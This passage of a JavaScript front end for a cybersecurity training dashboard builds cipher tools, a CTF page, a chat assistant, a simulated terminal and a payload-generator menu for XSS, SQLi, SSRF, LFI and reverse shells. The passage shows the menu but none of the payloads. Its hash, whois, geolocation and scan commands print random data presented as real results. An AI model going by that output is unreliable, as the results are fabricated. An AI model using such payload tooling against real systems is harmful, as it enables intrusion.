        <button class="cyber-btn warning" onclick="swapIO()">⇌ SWAP</button>
        <button class="cyber-btn" style="color:var(--text2);border-color:var(--border)" onclick="copyOutput()">📋 COPY OUTPUT</button>
        <button class="cyber-btn danger" onclick="clearEncoder()">✕ CLEAR</button>
      </div>
      <div id="enc-info" class="font-mono fs11 text-muted"></div>
    </div>
  </div>
  <div class="grid-2 mt16">
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🔤</span> CAESAR CIPHER</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
        <input class="cyber-input" id="caesar-text" placeholder="Text to shift...">
        <div style="display:flex;gap:10px;align-items:center">
          <label class="font-mono fs12">Key (1-25):</label>
          <input class="cyber-input" id="caesar-key" type="number" min="1" max="25" value="3" style="width:80px">
        </div>
        <div class="btn-row">
          <button class="cyber-btn primary" onclick="doCaesar(1)">ENCRYPT</button>
          <button class="cyber-btn secondary" onclick="doCaesar(-1)">DECRYPT</button>
          <button class="cyber-btn warning" onclick="doCaesarBrute()">BRUTE FORCE</button>
        </div>
        <div id="caesar-result" class="result-box" style="display:none;max-height:200px;overflow-y:auto"></div>
      </div>
    </div>
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🔒</span> XOR CIPHER</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
        <input class="cyber-input" id="xor-text" placeholder="Text or hex string...">
        <input class="cyber-input" id="xor-key" placeholder="XOR key (e.g. 0x7F or 'secret')">
        <div class="btn-row">
          <button class="cyber-btn primary" onclick="doXOR()">⊕ XOR</button>
          <button class="cyber-btn secondary" onclick="doXORHex()">⊕ XOR → HEX</button>
        </div>
        <div id="xor-result" class="result-box" style="display:none"></div>
      </div>
    </div>
  </div>`;
}

// ─── PAYLOADS PAGE ─────────────────────────────────────────────
function buildPayloadsPage() {
  return `<div class="section-title">💣 PAYLOADS GENERATOR</div>
  <div class="card">
    <div class="card-header"><div class="card-title"><span class="ct-icon">💣</span> QUICK PAYLOADS (XSS / SQLi / RCE)</div></div>
    <div class="card-body">
      <div style="display:flex;flex-direction:column;gap:12px">
        <select class="cyber-select" id="payload-type" onchange="generatePayload()">
          <option value="" disabled selected>Select an attack vector...</option>
          <option value="xss">Cross-Site Scripting (XSS)</option>
          <option value="sqli">SQL Injection</option>
          <option value="ssrf">Server-Side Request Forgery (SSRF)</option>
          <option value="lfi">Local File Inclusion (LFI)</option>
          <option value="revshell">Reverse Shell</option>
        </select>
        <div id="payload-options" style="display:none;flex-direction:row;gap:10px">
          <input class="cyber-input" id="payload-ip" placeholder="LHOST (IP) for RevShell" value="10.0.0.1">
          <input class="cyber-input" id="payload-port" placeholder="LPORT for RevShell" value="4444">
          <button class="cyber-btn primary" onclick="generatePayload()">GENERATE</button>
        </div>
        <textarea class="cyber-input font-mono text-cyan" id="payload-output" rows="8" readonly placeholder="Payload will appear here..."></textarea>
      </div>
    </div>
  </div>`;
}

// ─── DATA BREACH PAGE ──────────────────────────────────────────
function buildBreachPage() {
  return `<div class="section-title">🩸 DATA BREACH CHECKER</div>
  <div class="card">
    <div class="card-header"><div class="card-title"><span class="ct-icon">🔎</span> CHECK EXPOSED EMAILS / DOMAINS</div></div>
    <div class="card-body">
      <div style="display:flex;gap:10px;flex-wrap:wrap">
        <input class="cyber-input" id="breach-email" placeholder="Enter email or domain..." style="flex:1">
        <button class="cyber-btn danger" onclick="checkBreach()">Check Leak</button>
      </div>
      <div id="breach-results" style="margin-top:12px;padding:12px;border:1px dashed var(--border);border-radius:4px;display:none;"></div>
    </div>
  </div>`;
}

// ─── INTEL PAGE ────────────────────────────────────────────────
function buildIntelPage() {
  const intel = INTEL_FEED.map(item => `
<div class="intel-item">
  <div class="intel-icon">${item.icon}</div>
  <div class="intel-content">
    <div class="intel-source">
      <span>${item.srcTag}</span>
      <span>·</span><span>${item.time} ago</span>
      ${item.tags.map(t => `<span class="intel-tag">${t}</span>`).join('')}
    </div>
    <div class="intel-title">${esc(item.title)}</div>
    <div class="intel-excerpt">${esc(item.excerpt)}</div>
  </div>
</div>`).join('');

  const cveRows = CVE_DATA.map(c => `
<div class="cve-item" onclick="toast('CVE ${esc(c.id)} — CVSS ${c.score}','warning')">
  <span class="cve-id">${esc(c.id)}</span>
  <span class="cve-score ${c.lvl}">${c.score}</span>
  <span class="cve-desc">${esc(c.sdesc)}</span>
  <span class="cve-date">${c.date}</span>
</div>`).join('');

  return `<div class="section-title">📡 THREAT INTELLIGENCE</div>
  <div class="grid-1-2">
    <div class="card">
      <div class="card-header">
        <div class="card-title"><span class="ct-icon">🔍</span> CVE DATABASE</div>
        <div style="display:flex;gap:6px">
          <input class="cyber-input" id="cve-search" placeholder="Search CVE..." style="width:140px;padding:4px 10px;font-size:12px" oninput="searchCVE(this.value)">
        </div>
      </div>
      <div class="card-body" id="cve-list">${cveRows}</div>
    </div>
    <div class="card">
      <div class="card-header">
        <div class="card-title"><span class="ct-icon">📰</span> SECURITY NEWS FEED</div>
        <button class="cyber-btn secondary" style="padding:4px 10px;font-size:10px" onclick="toast('📡 Feed rafraîchi','success')">REFRESH</button>
      </div>
      <div class="card-body">${intel}</div>
    </div>
  </div>`;
}

// ─── CTF PAGE ─────────────────────────────────────────────────
function buildCTFPage() {
  const solvedCount = S.ctf.filter(c => c.solved).length;
  const challenges = S.ctf.map(c => `
<div class="ctf-card ${c.solved ? 'solved' : ''}" id="ctf-${c.id}">
  <div class="ctf-header">
    <span class="ctf-cat ${c.cat}">${c.catLabel}</span>
    <span class="ctf-pts">${c.pts} pts</span>
  </div>
  <div class="ctf-name">${esc(c.name)} ${c.solved ? '✅' : ''}</div>
  <div class="ctf-desc">${esc(c.desc)}</div>
  <div class="ctf-difficulty">Difficulty: <span class="font-mono ${c.diff === 'Easy' ? 'text-green' : c.diff === 'Medium' ? 'text-orange' : 'text-red'}">${c.diff}</span></div>
  ${c.solved ? `<div class="ctf-solved-badge mt8">✅ SOLVED — +${c.pts} points</div>` : `
  <div class="ctf-flag-input">
    <input id="flag-${c.id}" placeholder="CTF{flag...}" autocomplete="off">
    <button onclick="submitFlag(${c.id})">SUBMIT</button>
  </div>
  <div class="font-mono fs11 text-muted mt8" style="cursor:pointer" onclick="showHint(${c.id})">💡 Hint (click)</div>
  <div id="hint-${c.id}" class="font-mono fs11 text-orange mt4" style="display:none">${esc(c.hint)}</div>`}
</div>`).join('');

  return `<div class="section-title">⚑ CTF ARENA</div>
  <div class="ctf-score-banner">
    <div>
      <div class="csb-label">YOUR TOTAL SCORE</div>
      <div class="csb-score">${S.ctfScore} <span style="font-size:16px;color:var(--text2)">pts</span></div>
    </div>
    <div style="text-align:right">
      <div class="csb-label">CHALLENGES</div>
      <div class="csb-score" style="color:var(--cyan)">${solvedCount}<span style="font-size:16px;color:var(--text2)">/${S.ctf.length}</span></div>
    </div>
    <div style="text-align:right">
      <div class="csb-label">GLOBAL RANK</div>
      <div class="csb-score" style="color:var(--yellow)">#${ME.rank}</div>
    </div>
    <div style="text-align:right">
      <div class="csb-label">COMPLETION</div>
      <div class="csb-score" style="color:var(--orange)">${Math.round(solvedCount / S.ctf.length * 100)}%</div>
    </div>
  </div>
  <div class="ctf-grid">${challenges}</div>`;
}

// ─── AI PAGE ──────────────────────────────────────────────────
function buildAIPage() {
  const msgs = S.aiMsgs.map(m => `
<div class="ai-msg ${m.role}">
  <div class="ai-msg-bubble">${esc(m.text)}</div>
  <div class="ai-msg-meta">${m.role === 'ai' ? '🤖 CyberAI · Claude' : '👤 Salim'} · ${m.time || now()}</div>
</div>`).join('');

  const quickBtns = [
    'Explique CVE-2024-6387 (regreSSHion)',
    'Techniques de pentesting web OWASP Top 10',
    'Comment sécuriser une API Node.js/Express ?',
    'Explique le XSS et comment le prévenir',
    'Crée un rapport de pentest professionnel',
    'Qu\'est-ce que le OSINT et ses outils ?',
  ];

  return `<div class="section-title">🤖 AI SECURITY ASSISTANT</div>
  <div class="card" style="height:calc(100vh - 180px);display:flex;flex-direction:column">
    <div class="card-header">
      <div class="card-title"><span class="ct-icon">🤖</span> CLAUDE AI — CYBERSECURITY EXPERT</div>
      <div style="display:flex;align-items:center;gap:8px">
        <div class="tb-dot g"></div>
        <span class="font-mono fs11 text-muted">Connected · claude-sonnet</span>
      </div>
    </div>
    <div class="ai-messages" id="ai-messages">
      ${msgs}
      ${S.aiTyping ? `<div class="ai-typing-bubble"><div class="ai-typing-dot"></div><div class="ai-typing-dot"></div><div class="ai-typing-dot"></div></div>` : ''}
    </div>
    <div class="ai-quick-btns">
      ${quickBtns.map(q => `<button class="ai-quick" onclick="setAIMsg('${esc(q)}')">${esc(q.length > 35 ? q.substring(0, 35) + '…' : q)}</button>`).join('')}
    </div>
    <div class="ai-input-row">
      <textarea class="ai-textarea" id="ai-input" placeholder="Ask CyberAI anything about security..." rows="1"
        onkeydown="if((event.ctrlKey||event.metaKey)&&event.key==='Enter')sendAI()"
        oninput="this.style.height='auto';this.style.height=Math.min(this.scrollHeight,120)+'px'"></textarea>
      <button class="ai-send" onclick="sendAI()" title="Send (Ctrl+Enter)">▶</button>
    </div>
  </div>`;
}

// ─── PROFILE PAGE ─────────────────────────────────────────────
function buildProfilePage() {
  return `<div class="section-title">👤 SECURITY RESEARCHER PROFILE</div>
  <div class="profile-header">
    <div class="profile-cover">
      <div class="profile-cover-grid"></div>
      <div class="profile-cover-hex" style="background:transparent;border:none;"><img src="img/logo.svg" style="width:60px;height:60px;position:relative;z-index:2;filter:drop-shadow(0 0 10px rgba(0,255,136,0.6));"></div>
    </div>
    <div class="profile-info-row">
      <div class="profile-avatar-wrap" style="background:transparent;border:1px solid var(--border);"><img src="img/logo.svg" style="width:36px;height:36px;"></div>
      <div style="flex:1">
        <div class="profile-name">${ME.name}</div>
        <div class="profile-handle">${ME.handle} · ${ME.role}</div>
        <div class="profile-bio">${ME.bio}</div>
        <div class="profile-stats">
          <div><div class="pstat-val">${ME.pts}</div><div class="pstat-lbl">CTF POINTS</div></div>
          <div><div class="pstat-val">#${ME.rank}</div><div class="pstat-lbl">GLOBAL RANK</div></div>
          <div><div class="pstat-val">${S.ctf.filter(c => c.solved).length}</div><div class="pstat-lbl">SOLVED</div></div>
          <div><div class="pstat-val">${CVE_DATA.length}</div><div class="pstat-lbl">CVEs TRACKED</div></div>
        </div>
        <div class="profile-badges">
          ${ME.badges.map((b, i) => { const cls = ['green', 'cyan', 'orange', 'purple', 'green']; return `<div class="profile-badge ${cls[i % cls.length]}">◈ ${b}</div>` }).join('')}
        </div>
      </div>
    </div>
  </div>
  <div class="grid-2">
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">📈</span> SKILL MATRIX</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:14px">
        ${[
      { skill: 'Web Penetration Testing', val: 88, color: 'green' },
      { skill: 'MERN Stack Development', val: 95, color: 'cyan' },
      { skill: 'Reverse Engineering', val: 65, color: 'orange' },
      { skill: 'Network Security', val: 78, color: 'green' },
      { skill: 'Cryptography', val: 72, color: 'cyan' },
      { skill: 'OSINT & Recon', val: 82, color: 'green' },
      { skill: 'Forensics', val: 60, color: 'orange' },
      { skill: 'AI / Machine Learning', val: 75, color: 'cyan' },
    ].map(s => `<div>
          <div class="flex-between mb8"><span class="font-mono fs12">${s.skill}</span><span class="font-mono fs12 text-${s.color}">${s.val}%</span></div>
          <div class="cyber-progress"><div class="cyber-progress-fill ${s.color}" style="width:${s.val}%"></div></div>
        </div>`).join('')}
      </div>
    </div>
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🏆</span> ACHIEVEMENTS</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:10px">
        ${[
      { icon: '🥇', title: 'First Blood', desc: 'Premier à résoudre un CTF challenge', done: true },
      { icon: '🔓', title: 'SQL Master', desc: 'Résoudre 5 challenges SQLi', done: true },
      { icon: '🕵️', title: 'OSINT Pro', desc: 'Trouver 3 drapeaux via OSINT', done: false },
      { icon: '🔐', title: 'Crypto Wizard', desc: 'Résoudre 3 challenges crypto', done: false },
      { icon: '💉', title: 'Web Pentester', desc: 'Exploiter 5 vulns web', done: true },
      { icon: '🏴', title: 'Capture The Flag x10', desc: 'Résoudre 10 challenges', done: false },
      { icon: '🤖', title: 'AI Researcher', desc: "Utiliser l'IA 50 fois", done: true },
      { icon: '🌐', title: 'Network Ninja', desc: 'Scanner 10 réseaux différents', done: false },
    ].map(a => `<div style="display:flex;align-items:center;gap:10px;padding:8px;border-radius:6px;${a.done ? 'background:rgba(0,255,136,.04);border:1px solid rgba(0,255,136,.15)' : 'opacity:.4'}">
          <span style="font-size:24px">${a.icon}</span>
          <div style="flex:1"><div class="font-mono fs13 ${a.done ? 'text-green' : ''}">${a.title}</div><div class="font-mono fs11 text-muted">${a.desc}</div></div>
          ${a.done ? '<span class="font-mono fs11 text-green">✓ DONE</span>' : '<span class="font-mono fs11 text-muted">LOCKED</span>'}
        </div>`).join('')}
      </div>
    </div>
  </div>`;
}

// ─── SETTINGS PAGE ─────────────────────────────────────────────
function buildSettingsPage() {
  return `<div class="section-title">⚙ SETTINGS</div>
  <div class="grid-2">
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">⚙</span> SYSTEM PREFERENCES</div></div>
      <div class="card-body">
        ${SETTINGS_CONFIG.map(s => `<div class="setting-row">
          <div>
            <div class="setting-label">${s.label}</div>
            <div class="setting-sub">${s.sub}</div>
          </div>
          <div class="toggle-btn ${S.settings[s.id] ? 'on' : ''}" onclick="toggleSetting('${s.id}')"></div>
        </div>`).join('')}
      </div>
    </div>
    <div>
      <div class="card mb16">
        <div class="card-header"><div class="card-title"><span class="ct-icon">🔑</span> API CONFIGURATION</div></div>
        <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
          <div>
            <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">ANTHROPIC API KEY</label>
            <input class="cyber-input" type="password" placeholder="sk-ant-..." value="">
          </div>
          <div>
            <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">AI MODEL</label>
            <select class="cyber-select">
              <option>claude-sonnet-4-20250514 (Recommended)</option>
              <option>claude-opus-4-6</option>
              <option>claude-haiku-4-5</option>
            </select>
          </div>
          <button class="cyber-btn primary" onclick="toast('✓ Configuration sauvegardée','success')">SAVE CONFIG</button>
        </div>
      </div>
      <div class="card">
        <div class="card-header"><div class="card-title"><span class="ct-icon">ℹ️</span> ABOUT CYBERAI</div></div>
        <div class="card-body" style="font-family:var(--font-mono);font-size:12px;display:flex;flex-direction:column;gap:8px;color:var(--text2)">
          <div>Version: <span class="text-green">3.0.0</span></div>
          <div>Author: <span class="text-cyan">Salim Elghazoui</span></div>
          <div>Company: <span class="text-cyan">Dev & Solutions Digitales</span></div>
          <div>Stack: <span class="text-green">HTML5 · CSS3 · Vanilla JS</span></div>
          <div>AI: <span class="text-green">Claude (Anthropic)</span></div>
          <div>Build: <span class="text-green">${new Date().toISOString().split('T')[0]}</span></div>
          <div class="mt8" style="padding-top:8px;border-top:1px solid var(--border);color:var(--text3)">
            CyberAI — Platform de recherche en cybersécurité.<br>
            Usage éducatif uniquement. 🇲🇦
          </div>
        </div>
      </div>
    </div>
  </div>`;
}

// ─── NOTIFICATIONS ─────────────────────────────────────────────
function buildNotifPanel() {
  const notifs = [
    { icon: '🚨', text: 'Nouvelle alerte CRITIQUE : CVE-2024-6387 OpenSSH RCE', time: '3 min', unread: true },
    { icon: '⚑', text: 'CTF Challenge "Buffer Overflow 101" — Hint disponible', time: '15 min', unread: true },
    { icon: '🤖', text: "L'IA a terminé l'analyse du rapport de sécurité", time: '1h', unread: true },
    { icon: '🌍', text: 'Scan réseau 192.168.1.0/24 terminé — 12 hosts actifs', time: '2h', unread: false },
    { icon: '📡', text: 'Nouveau threat intel : Campagne phishing Maroc', time: '3h', unread: false },
  ];
  return `<div class="notif-panel" id="notif-panel">
    <div class="notif-header">
      <div class="notif-title">NOTIFICATIONS</div>
      <span class="notif-clear" onclick="toast('Toutes les notifications effacées','info');toggleNotif()">Tout effacer</span>
    </div>
    ${notifs.map(n => `<div class="notif-item">
      <div class="notif-icon">${n.icon}</div>
      <div class="notif-text">${n.text}</div>
      <div style="display:flex;flex-direction:column;align-items:flex-end;gap:4px">
        <span class="notif-time">${n.time}</span>
        ${n.unread ? '<div class="notif-unread"></div>' : ''}
      </div>
    </div>`).join('')}
  </div>`;
}

// ─── ACTIONS / LOGIC ──────────────────────────────────────────
function go(page) { S.page = page; S.notifOpen = false; renderApp() }
function toggleNotif() { S.notifOpen = !S.notifOpen; renderApp() }
function toggleSetting(id) { S.settings[id] = !S.settings[id]; renderPage() }

// ─── LIVE CLOCK ────────────────────────────────────────────────
function startLiveTicker() {
  setInterval(() => {
    const el = document.getElementById('live-counter');
    if (el) { const d = new Date(); el.textContent = d.toLocaleTimeString('fr-FR') }
    // animate stat
    const st = document.getElementById('stat-threats');
    if (st && Math.random() < .05) {
      S.threatTick++;
      if (st) st.textContent = THREAT_FEED.length + S.threatTick;
    }
  }, 1000);
}

// ─── THREAT MAP ────────────────────────────────────────────────
function drawThreatMap() {
  const canvas = document.getElementById('threat-map-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const W = canvas.width = canvas.parentElement.offsetWidth;
  const H = canvas.height = 300;
  // Dark background
  ctx.fillStyle = '#010a14'; ctx.fillRect(0, 0, W, H);
  // Grid lines
  ctx.strokeStyle = 'rgba(0,255,136,.06)'; ctx.lineWidth = .5;
  for (let x = 0; x < W; x += W / 12) { ctx.beginPath(); ctx.moveTo(x, 0); ctx.lineTo(x, H); ctx.stroke() }
  for (let y = 0; y < H; y += H / 6) { ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(W, y); ctx.stroke() }
  // Rough world map outline (simplified)
  ctx.strokeStyle = 'rgba(0,255,136,.2)'; ctx.lineWidth = 1;
  // Simplified continents as bezier curves
  const continents = [
    // North America
    [[.08, .25], [.10, .18], [.18, .15], [.22, .20], [.25, .32], [.18, .38], [.08, .35]],
    // South America
    [[.22, .38], [.26, .38], [.30, .48], [.28, .65], [.22, .68], [.18, .58], [.20, .45]],
    // Europe
    [[.44, .18], [.52, .14], [.56, .18], [.54, .26], [.46, .28], [.42, .24]],
    // Africa
    [[.46, .30], [.56, .28], [.60, .40], [.58, .60], [.48, .68], [.40, .56], [.42, .38]],
    // Asia
    [[.55, .14], [.75, .10], [.88, .20], [.90, .35], [.80, .40], [.62, .38], [.54, .28]],
    // Australia
    [[.78, .55], [.88, .52], [.90, .62], [.82, .68], [.75, .62]],
  ];
  continents.forEach(pts => {
    if (pts.length < 3) return;
    ctx.beginPath();
    ctx.moveTo(pts[0][0] * W, pts[0][1] * H);
    pts.forEach(p => ctx.lineTo(p[0] * W, p[1] * H));
    ctx.closePath(); ctx.fillStyle = 'rgba(0,40,20,.6)'; ctx.fill();
    ctx.stroke();
  });
  // Attack dots
  const attacks = [
    { x: .55, y: .35, r: 8, color: '#ff2244', pulse: true },   // RU
    { x: .85, y: .35, r: 6, color: '#ff8800', pulse: false },   // CN
    { x: .48, y: .22, r: 5, color: '#ff2244', pulse: true },    // EU
    { x: .14, y: .30, r: 7, color: '#ff8800', pulse: false },   // US
    { x: .48, y: .40, r: 4, color: '#ffcc00', pulse: false },   // MA
    { x: .18, y: .28, r: 5, color: '#ff8800', pulse: false },   // CA
    { x: .62, y: .22, r: 5, color: '#00ff88', pulse: false },   // IN
  ];
  let anim = 0;
  function animateMap() {
    // Clear attack areas
    attacks.forEach(a => {
      ctx.clearRect(a.x * W - 30, a.y * H - 30, 60, 60);
      ctx.fillStyle = 'rgba(1,10,20,.9)'; ctx.fillRect(a.x * W - 30, a.y * H - 30, 60, 60);
    });
    attacks.forEach(a => {
      const r = a.r;
      // Pulse ring
      if (a.pulse) {
        const pr = (r + 4 + Math.sin(anim * .1) * 6);
        ctx.beginPath(); ctx.arc(a.x * W, a.y * H, pr, 0, Math.PI * 2);
        ctx.strokeStyle = a.color.replace(')', ',0.3)').replace('rgb', 'rgba');
        if (ctx.strokeStyle === 'rgba()') { ctx.strokeStyle = a.color + '55' }
        ctx.strokeStyle = a.color + '44'; ctx.lineWidth = 2; ctx.stroke();
      }
      // Core dot
      ctx.beginPath(); ctx.arc(a.x * W, a.y * H, r, 0, Math.PI * 2);
      ctx.fillStyle = a.color; ctx.shadowColor = a.color; ctx.shadowBlur = 12; ctx.fill();
      ctx.shadowBlur = 0;
    });
    // Draw lines between some
    ctx.strokeStyle = 'rgba(255,34,68,.15)'; ctx.lineWidth = 1; ctx.setLineDash([3, 6]);
    [[0, 3], [1, 2], [2, 4]].forEach(([i, j]) => {
      ctx.beginPath();
      ctx.moveTo(attacks[i].x * W, attacks[i].y * H);
      ctx.lineTo(attacks[j].x * W, attacks[j].y * H);
      ctx.stroke();
    });
    ctx.setLineDash([]);
    anim++;
    // Update counter
    const mc = document.getElementById('map-count');
    if (mc) mc.textContent = `${attacks.length} active threats`;
    requestAnimationFrame(animateMap);
  }
  animateMap();
}

// ─── TERMINAL ──────────────────────────────────────────────────
const TERM_COMMANDS = {
  help: () => [
    { t: 'success', text: '┌─ Available Commands ─────────────────────────────' },
    { t: 'term-line', text: '  help          Show this help' },
    { t: 'term-line', text: '  whoami        Show current user' },
    { t: 'term-line', text: '  scan [ip]     Simulate TCP port scan' },
    { t: 'term-line', text: '  ping [host]   Simulate ping' },
    { t: 'term-line', text: '  nmap [ip]     Service detection scan' },
    { t: 'term-line', text: '  whois [dom]   WHOIS lookup' },
    { t: 'term-line', text: '  hash [text]   SHA-256 hash' },
    { t: 'term-line', text: '  encode [txt]  Base64 encode' },
    { t: 'term-line', text: '  decode [txt]  Base64 decode' },
    { t: 'term-line', text: '  caesar [n] t  Caesar cipher' },
    { t: 'term-line', text: '  ip [addr]     IP geolocation' },
    { t: 'term-line', text: '  cvesearch [q] Search CVE DB' },
    { t: 'term-line', text: '  clear         Clear terminal' },
    { t: 'success', text: '└─────────────────────────────────────────────────' },
  ],
  whoami: () => [
    { t: 'success', text: `User    : ${ME.name}` },
    { t: 'success', text: `Handle  : ${ME.handle}` },
    { t: 'success', text: `Role    : ${ME.role}` },
    { t: 'success', text: `Level   : ${ME.level}` },
    { t: 'success', text: `CTF Pts : ${ME.pts} (#${ME.rank})` },
    { t: 'success', text: `OS      : CyberAI v3.0 — Secure Kernel` },
  ],
  clear: () => { S.termLines = []; return [] },
};

function addTermLines(lines) {
  lines.forEach(l => S.termLines.push(l));
  const body = document.getElementById('term-body');
  if (body) {
    body.innerHTML = S.termLines.map(l => `<div class="term-line ${l.t}">${l.t === 'cmd' ? `<span class="prompt">┌─[</span><span class="host">salim@cyberai</span><span class="prompt">]─$</span> ` : ''}${esc(l.text)}</div>`).join('');
    body.scrollTop = body.scrollHeight;
  }
}

function runCommand(raw) {
  const parts = raw.trim().split(/\s+/);
  const cmd = parts[0].toLowerCase();
  const args = parts.slice(1);
  S.termLines.push({ t: 'cmd', text: raw });
  const known = TERM_COMMANDS[cmd];
  if (known) { const r = known(args); if (r) addTermLines(r); else addTermLines([]) }
  else { processTermCmd(cmd, args, raw) }
}

function processTermCmd(cmd, args, raw) {
  switch (cmd) {
    case 'ping': {
      const host = args[0] || '8.8.8.8';
      const lines = [{ t: 'info', text: `PING ${host} (simulated):` }];
      for (let i = 0; i < 4; i++) { const ms = rand(8, 120); lines.push({ t: 'success', text: `64 bytes from ${host}: icmp_seq=${i + 1} ttl=64 time=${ms}ms` }) }
      lines.push({ t: 'info', text: `--- ${host} ping statistics --- 4 packets transmitted, 4 received, 0% packet loss` });
      addTermLines(lines); break;
    }
    case 'scan':
    case 'nmap': {
      const ip = args[0] || '192.168.1.1';
      const isSV = cmd === 'nmap' || args.includes('-sV');
      const openPorts = [22, 80, 443, 3306, 8080].filter(() => Math.random() > .3);
      const lines = [
        { t: 'info', text: `Starting CyberAI Scan at ${new Date().toISOString()}` },
        { t: 'info', text: `Scan report for ${ip}` },
        { t: 'info', text: `Host is up (${rand(1, 15)}ms latency)` },
        { t: 'info', text: 'PORT      STATE  SERVICE' + (isSV ? '  VERSION' : '') },
      ];
      openPorts.forEach(p => {
        lines.push({ t: 'success', text: `${String(p).padEnd(9)} open   ${(PORT_SERVICES[p] || 'unknown').padEnd(8)}${isSV ? ' Apache/2.4 (Ubuntu)' : ''}` });
      });
      if (openPorts.length === 0) lines.push({ t: 'info', text: 'All 1000 scanned ports are filtered' });
      lines.push({ t: 'info', text: `${openPorts.length} open port(s) on ${ip}` });
      addTermLines(lines); break;
    }
    case 'whois': {
      const d = args[0] || 'example.com';
      addTermLines([
        { t: 'info', text: `WHOIS data for ${d}:` },
        { t: 'success', text: `Domain Name: ${d.toUpperCase()}` },
        { t: 'success', text: `Registrar: GoDaddy.com, LLC` },
        { t: 'success', text: `Created: ${rand(2010, 2022)}-0${rand(1, 9)}-${rand(10, 28)}` },
        { t: 'success', text: `Expires: ${rand(2025, 2030)}-0${rand(1, 9)}-${rand(10, 28)}` },
        { t: 'success', text: `Name Servers: ns1.${d}, ns2.${d}` },
        { t: 'info', text: `Status: clientTransferProhibited` },
      ]); break;
    }
    case 'hash': {
      const txt = args.join(' ') || 'test';
      const fake = '0'.repeat(64).split('').map(() => '0123456789abcdef'[rand(0, 15)]).join('');
      addTermLines([
        { t: 'info', text: `Hashing: "${txt}"` },
        { t: 'success', text: `SHA-256: ${fake}` },
      ]); break;
    }
    case 'encode': {
      try {
        const txt = args.join(' ');
        addTermLines([{ t: 'success', text: `Base64: ${btoa(unescape(encodeURIComponent(txt))) || '(empty)'}` }]);
      } catch { addTermLines([{ t: 'err', text: 'Encode error' }]) }
      break;
    }
    case 'decode': {
      try {
        const txt = args.join(' ');
        addTermLines([{ t: 'success', text: `Decoded: ${decodeURIComponent(escape(atob(txt))) || '(empty)'}` }]);
      } catch { addTermLines([{ t: 'err', text: 'Invalid base64 string' }]) }
      break;
    }
    case 'caesar': {
      const key = parseInt(args[0]) || 3; const txt = (args.slice(1).join(' ') || 'hello');
      const enc = txt.split('').map(c => { if (/[a-z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 97 + key) % 26 + 97); if (/[A-Z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 65 + key) % 26 + 65); return c; }).join('');
      addTermLines([{ t: 'success', text: `Caesar-${key}: ${enc}` }]); break;
    }
    case 'ip': {
      const ip = args[0] || '8.8.8.8';
      const countries = ['United States', 'Germany', 'France', 'Netherlands', 'Morocco', 'Japan'];
      const cities = ['Mountain View', 'Frankfurt', 'Paris', 'Amsterdam', 'Casablanca', 'Tokyo'];
      const i = rand(0, 5);
      addTermLines([
        { t: 'info', text: `GeoIP Lookup: ${ip}` },
        { t: 'success', text: `Country: ${countries[i]}` },
        { t: 'success', text: `City:    ${cities[i]}` },
        { t: 'success', text: `ISP:     AS15169 Google LLC` },
        { t: 'success', text: `Lat/Lon: ${(rand(-900, 900) / 10).toFixed(2)}, ${(rand(-1800, 1800) / 10).toFixed(2)}` },
        { t: 'success', text: `Proxy:   ${Math.random() > .7 ? 'YES — Likely VPN/Tor' : 'NO'}` },
      ]); break;
    }
    case 'cvesearch': {
      const q = (args.join(' ') || '').toLowerCase();
      const found = CVE_DATA.filter(c => c.sdesc.toLowerCase().includes(q) || c.id.toLowerCase().includes(q));
      if (found.length === 0) { addTermLines([{ t: 'warn', text: 'No CVEs found for query: ' + q }]) }
      else { addTermLines([{ t: 'info', text: `Found ${found.length} CVE(s) matching "${q}":` }, ...found.map(c => ({ t: 'success', text: `${c.id} [${c.score}] ${c.sdesc}` }))]) }
      break;
    }
    default:
      addTermLines([{ t: 'err', text: `command not found: ${cmd} — type 'help' for available commands` }]);
  }
}

function bindTerminal() {
  const inp = document.getElementById('term-input');
  if (!inp) return;
  let history = []; let histIdx = -1;
  inp.focus();
  inp.addEventListener('keydown', e => {
    if (e.key === 'Enter' && inp.value.trim()) {
      history.unshift(inp.value); histIdx = -1;
      runCommand(inp.value); inp.value = '';
    } else if (e.key === 'ArrowUp') { histIdx = Math.min(histIdx + 1, history.length - 1); inp.value = history[histIdx] || '' }
    else if (e.key === 'ArrowDown') { histIdx = Math.max(histIdx - 1, -1); inp.value = history[histIdx] || '' }
  });
}

// ─── SCANNER ──────────────────────────────────────────────────
function runScan() {
  const target = document.getElementById('scan-target')?.value.trim() || '192.168.1.1';
  const ports = document.getElementById('scan-ports')?.value || '1-1000';
  const type = document.getElementById('scan-type')?.value || 'tcp';
  const prog = document.getElementById('scan-progress');
  const bar = document.getElementById('scan-bar');
  const status = document.getElementById('scan-status');
  const res = document.getElementById('scan-results');
  if (prog) prog.style.display = 'block';
  if (res) res.innerHTML = `<span class="sr-header"># Scanning ${target} (${ports}) [${type.toUpperCase()}]...</span>`;
  toast('⌖ Scan started — ' + target, 'info');
  let pct = 0;
  const iv = setInterval(() => {
    pct = Math.min(pct + rand(2, 8), 100);
    if (bar) bar.style.width = pct + '%';
    if (status) status.textContent = `Scanning port ${Math.floor(pct * 10) + 1}...`;
    if (pct >= 100) {
      clearInterval(iv);
      if (prog) prog.style.display = 'none';
      const openPorts = Object.entries(PORT_SERVICES).filter(() => Math.random() > .5).slice(0, rand(4, 10));
      const closedCount = rand(900, 990);
      let html = `<span class="sr-header"># CyberAI Scan Report — ${target}</span>\n`;
      html += `<span class="sr-header"># Host is up (${rand(1, 50)}ms latency). ${new Date().toISOString()}</span>\n\n`;
      html += `<table class="port-table"><thead><tr><th>PORT</th><th>STATE</th><th>SERVICE</th><th>VERSION</th></tr></thead><tbody>`;
      openPorts.forEach(([p, s]) => {
